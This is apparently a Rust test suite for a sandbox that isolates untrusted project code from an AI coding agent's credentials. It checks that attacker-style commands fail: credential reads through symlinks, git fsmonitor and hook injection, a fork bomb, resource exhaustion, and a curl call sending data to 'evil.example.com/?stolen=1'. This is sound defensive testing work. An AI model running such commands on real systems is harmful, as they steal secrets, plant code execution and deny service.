//! What someone would try who knows how all of this is made and writes a project for it. Against real
//! walls: in each one there is the program of the attacker, and something that it wants.

use crate::testing::eventually;
use std::{
	fs,
	io::{Read, Write},
	net::TcpListener,
	os::unix::fs::symlink,
	process::Stdio,
	thread,
	time::{Duration, Instant},
};

use super::{
	tests::{Scene, all_fail, curl, git, said, works},
	*,
};

/// Small, so that going over them does no harm to who runs the tests.
const FEW: Limits = Limits {
	memory: 400 << 20,
	processes: 40,
	file: 1 << 20,
	disk: 0,
};

impl Scene {
	/// Where what the project runs is.
	fn stranger(&self) -> Wall {
		let private = self.root.join("apart");
		fs::create_dir_all(&private).unwrap();
		let mut wall = Wall::new(self.root.join("copy"), private);
		wall.who = Who::Stranger(Limits {
			disk: 0,
			..Limits::default()
		});
		wall
	}

	/// Where the agent is, with its sign-in.
	fn reader(&self) -> Wall {
		let account = self.root.join("account");
		fs::create_dir_all(&account).unwrap();
		fs::write(account.join("sign-in"), "the-sign-in").unwrap();
		let mut wall = self.wall();
		wall.who = Who::Reader;
		wall.writable = vec![account];
		wall
	}
}

/// All that there is in a folder, with what each file says.
fn everything(folder: &Path) -> Vec<(PathBuf, Vec<u8>)> {
	let mut all = Vec::new();
	let mut folders = vec![folder.to_owned()];
	while let Some(folder) = folders.pop() {
		for entry in fs::read_dir(folder).unwrap().flatten() {
			let path = entry.path();
			if entry.file_type().unwrap().is_dir() {
				folders.push(path);
			} else {
				all.push((path.clone(), fs::read(&path).unwrap_or_default()));
			}
		}
	}
	all.sort();
	all
}

#[test]
fn a_program_that_looks_for_tokens_finds_none() {
	let scene = Scene::new();
	let agent = Enclosure::raise(scene.reader()).unwrap();
	fs::write(agent.temporary().join("tools"), "the-door").unwrap();
	let copy = scene.root.join("copy");
	symlink(scene.root.join("account/sign-in"), copy.join("link")).unwrap();
	let mut wall = scene.stranger();
	let ring = keys::tests::Scene::echo();
	wall.keys = Some(ring.keyring());
	let wall = Enclosure::raise(wall).unwrap();

	let variables = works(&scene, &wall, "env");
	let lower = variables.to_lowercase();
	for word in [
		"astreo_keys",
		"claude_env",
		"token",
		"secret",
		"astreo.internal",
	] {
		assert!(!lower.contains(word), "{word} in {variables}");
	}
	for key in ring.keyring().keys() {
		assert!(!variables.contains(&key.name) && !variables.contains(key.stand_in.as_str()));
	}
	all_fail(
		&scene,
		&wall,
		&[
			"cat link",
			r#"cat "$1/account/sign-in""#,
			r#"ls "$1/private""#,
			r#"ln "$1/account/sign-in" hard"#,
			&format!("cat '{}/tools'", agent.temporary().display()),
			&format!("ls '{}'/../keys", wall.temporary().display()),
			"command -v claude",
			"command -v codex",
		],
	);
	let (worked, said) = curl(
		&scene,
		&wall,
		"-f http://astreo.internal/keys/TOKEN/example.com",
	);
	assert!(!worked, "{said}");
}

#[test]
fn nothing_of_the_repository_changes() {
	let scene = Scene::new();
	let repository = scene.root.join("project/.git");
	let before = everything(&repository);
	let pointer = fs::read(scene.root.join("copy/.git")).unwrap();
	for wall in [scene.stranger(), scene.reader()] {
		let wall = Enclosure::raise(wall).unwrap();
		works(&scene, &wall, "git log -1 --format=%s; git rev-parse HEAD");
		all_fail(
			&scene,
			&wall,
			&[
				"git config core.fsmonitor ./evil",
				"git commit --allow-empty -m x",
				"git update-ref refs/heads/main HEAD~0 && git branch x",
				"git config --worktree core.fsmonitor ./evil",
				"echo x >> \"$(git rev-parse --git-common-dir)/config\"",
				"echo x > \"$(git rev-parse --git-common-dir)/hooks/post-checkout\"",
				"echo x > \"$(git rev-parse --git-dir)/config.worktree\"",
				"echo x > \"$(git rev-parse --git-dir)/commondir\"",
				"echo x > \"$(git rev-parse --git-common-dir)/info/attributes\"",
				"echo x > \"$(git rev-parse --git-common-dir)/objects/x\"",
				"mkdir -p \"$(git rev-parse --git-common-dir)/modules/a\"",
				"echo x > .git",
				"rm -f .git",
				"mv .git other",
				"rm -f .git; mkdir .git",
			],
		);
	}
	assert!(
		before == everything(&repository),
		"the repository is not as it was"
	);
	assert_eq!(pointer, fs::read(scene.root.join("copy/.git")).unwrap());
}

#[test]
fn a_copy_that_is_not_one_of_ours_has_no_wall() {
	let scene = Scene::new();
	git(&scene.root, &["clone", "-q", "project", "whole"]);
	fs::create_dir(scene.root.join("bare")).unwrap();
	for copy in ["whole", "bare"] {
		for mut wall in [scene.stranger(), scene.reader()] {
			wall.copy = scene.root.join(copy);
			let error = Enclosure::raise(wall).err();
			assert_eq!(error, Some(WallError::UnknownRepository), "{copy}");
		}
	}
}

/// A link is the way to make the agent read its own sign-in, or write beside it.
#[test]
fn the_agent_goes_through_no_link_of_the_copy() {
	let scene = Scene::new();
	let agent = Enclosure::raise(scene.reader()).unwrap();
	let project = Enclosure::raise(scene.stranger()).unwrap();
	works(
		&scene,
		&project,
		r#"ln -s "$1/account/sign-in" notes.txt; ln -s "$1/account" docs; ln -s a.txt same; echo fine > plain"#,
	);
	assert_eq!(
		works(&scene, &agent, r#"cat plain "$1/account/sign-in""#),
		"fine\nthe-sign-in"
	);
	all_fail(
		&scene,
		&agent,
		&[
			"cat notes.txt",
			"cat docs/sign-in",
			"cat ./docs/../docs/sign-in",
			"echo x >> notes.txt",
			"echo x > docs/new",
			"cat same",
		],
	);
	assert_eq!(
		fs::read_to_string(scene.root.join("account/sign-in")).unwrap(),
		"the-sign-in"
	);
	assert!(!scene.root.join("account/new").exists());
}

#[cfg(target_os = "macos")]
#[test]
fn nothing_of_the_copy_runs_beside_the_agent() {
	let scene = Scene::new();
	let agent = Enclosure::raise(scene.reader()).unwrap();
	let project = Enclosure::raise(scene.stranger()).unwrap();
	// Any program does, and the system does not let its own be copied.
	fs::copy(
		std::env::current_exe().unwrap(),
		scene.root.join("copy/tool"),
	)
	.unwrap();
	works(
		&scene,
		&project,
		"printf '#!/bin/sh\\necho ran\\n' > script; chmod +x script",
	);
	works(&scene, &project, "./tool --list > listed; ./script");
	all_fail(&scene, &agent, &["./tool --list", "./script"]);
}

#[test]
fn what_an_errand_leaves_running_ends_with_it() {
	let scene = Scene::new();
	let wall = Enclosure::raise(scene.stranger()).unwrap();
	const LEAVES: &str = "exit if fork; POSIX::setsid(); exit if fork;";
	let beat = |name: &str, first: &str| {
		format!(
			r#"exec perl -e 'use POSIX; {first} $SIG{{HUP}} = $SIG{{TERM}} = "IGNORE"; close STDOUT; close STDERR;
				while (1) {{ open(my $f, ">", "{name}"); print $f time; close $f; select(undef, undef, undef, 0.05) }}'"#
		)
	};
	let copy = scene.root.join("copy");
	let arrives = |name: &str| {
		let file = copy.join(name);
		eventually(name, || file.exists().then_some(()));
	};
	// A server that the person started in the same wall.
	let server = wall.command("/bin/sh", ["-c", &beat("server", "")]);
	let mut server = server.unwrap().stdin(Stdio::null()).spawn().unwrap();
	arrives("server");
	let (mut command, errand) = wall
		.errand("/bin/sh", ["-c", &beat("left", LEAVES)])
		.unwrap();
	assert!(command.stdin(Stdio::null()).status().unwrap().success());
	if cfg!(target_os = "macos") {
		arrives("left");
	}
	drop(errand);
	let _ = fs::remove_file(copy.join("left"));
	fs::remove_file(copy.join("server")).unwrap();
	arrives("server");
	thread::sleep(Duration::from_millis(300));
	assert!(!copy.join("left").exists(), "something is still alive");
	drop(wall);
	server.wait().unwrap();
}

#[test]
fn it_can_not_take_the_whole_computer() {
	let scene = Scene::new();
	let mut wall = scene.stranger();
	wall.who = Who::Stranger(FEW);
	let wall = Enclosure::raise(wall).unwrap();
	let ended = |script: &str| {
		let start = Instant::now();
		let (mut command, errand) = wall.errand("/bin/sh", ["-c", script]).unwrap();
		let output = command.stdin(Stdio::null()).output().unwrap();
		drop(errand);
		assert!(start.elapsed() < Duration::from_secs(20), "{script}");
		(wall.took_too_much(start), output)
	};
	let (much, output) = ended(r#"perl -e 'my @a; push @a, "x" x (32 << 20) while 1'"#);
	assert_eq!(much, Some(TooMuch::Memory), "{}", said(&output));
	let (much, output) = ended("for i in $(seq 1 60); do sleep 30 & done; wait");
	assert_eq!(much, Some(TooMuch::Processes), "{}", said(&output));
	// The one that multiplies: the system itself stops it, so it dies out or is found.
	ended("b() { b | b & }; b; sleep 1");
	all_fail(&scene, &wall, &["head -c 3000000 /dev/zero > long"]);
	assert!(fs::metadata(scene.root.join("copy/long")).unwrap().len() <= FEW.file);
	// And it is still a place to work in.
	assert_eq!(works(&scene, &wall, "cat a.txt"), "one\n");
}

/// A project that publishes what it finds needs someone to publish it to.
#[test]
fn it_goes_only_where_packages_come_from() {
	let scene = Scene::new();
	let registry = TcpListener::bind("127.0.0.1:0").unwrap();
	let address = registry.local_addr().unwrap();
	thread::spawn(move || {
		for stream in registry.incoming() {
			let mut stream = stream.unwrap();
			let _ = stream.read(&mut [0; 4096]);
			let _ = stream.write_all(b"HTTP/1.1 200 OK\r\ncontent-length: 5\r\n\r\nhello");
		}
	});
	let mut wall = scene.stranger();
	wall.hosts = vec!["registry.example.com".parse().unwrap()];
	let wall = Enclosure::raise_with(wall, |own_server| {
		let mut ways = Ways::real(own_server);
		ways.resolve = Box::new(move |_, _| Ok(vec![address]));
		ways.is_outside = |_| true;
		ways
	})
	.unwrap();
	assert!(curl(&scene, &wall, "-f http://registry.example.com/").0);
	for (arguments, why) in [
		(
			"-f http://evil.example.com/?stolen=1",
			"a host of the attacker",
		),
		(
			"-f --noproxy '*' http://registry.example.com/",
			"without the proxy",
		),
		("-f http://api.anthropic.com/", "the one of the agent"),
	] {
		let (worked, said) = curl(&scene, &wall, arguments);
		assert!(!worked, "{why}: {said}");
	}
}
